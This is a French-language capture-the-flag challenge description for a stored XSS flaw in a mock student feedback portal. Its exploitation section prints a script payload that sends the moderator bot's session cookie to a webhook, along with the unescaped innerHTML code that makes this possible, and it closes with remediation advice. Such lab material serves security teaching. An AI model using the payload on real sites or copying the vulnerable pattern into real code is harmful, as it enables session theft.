# Défi CTF : XSS Stockée — Cookie Stealing & Session Hijacking

* **Catégorie** : Web - Client-Side
* **Difficulté** : Intermédiaire (2 / 5)
* **Points** : 100 pts
* **Image Docker** : `ctf/web-xss-stored:1.0`
* **Port interne** : `8080` (non-root)
* **Flag** : Dynamique (injecté via la variable d'environnement `FLAG` au démarrage du conteneur)

---

## 1. Contexte du Défi
Le portail `UPJV Campus Feedback` permet aux étudiants de poster des avis sur la vie du campus.
Un bot simulant le modérateur consulte automatiquement chaque avis déposé ou signalé afin de vérifier le respect des règles de la plateforme.

## 2. Vulnérabilité
Le contenu des avis soumis n'est ni assaini, ni échappé lors du rendu HTML sur la page des avis :
```javascript
card.innerHTML = `<div class="comment-body">${c.content}</div>`;
```

Un attaquant peut injecter du code JavaScript arbitraire qui s'exécutera dans le navigateur de tout utilisateur (dont l'administrateur / modérateur) consultant la page.

## 3. Méthodologie d'Exploitation
1. Découverte de l'onglet **Console d'Écoute (Webhook)** sur `/api/webhook` permettant de recevoir des requêtes HTTP internes sans avoir besoin d'un serveur externe (conteneurs isolés sans sortie internet).
2. Soumission d'un commentaire contenant le payload d'exfiltration :
   ```html
   <script>fetch('/api/webhook?cookie=' + encodeURIComponent(document.cookie))</script>
   ```
3. Le bot modérateur visite la page avec son cookie secret `ADMIN_TOKEN=CTF{...}`.
4. Consultation des logs du webhook pour extraire le flag.
5. Exécution du script automatisé `solution.py` :
   ```bash
   python solution.py http://localhost:8080
   ```

## 4. Remédiation
- Échapper tout contenu utilisateur avant son injection dans le DOM (`textContent` au lieu de `innerHTML`).
- Mettre en place des en-têtes HTTP de sécurité :
  - `Content-Security-Policy (CSP)` pour restreindre l'exécution de scripts inline.
  - Attribut `HttpOnly` sur les cookies sensibles de session pour interdire leur accès via `document.cookie`.
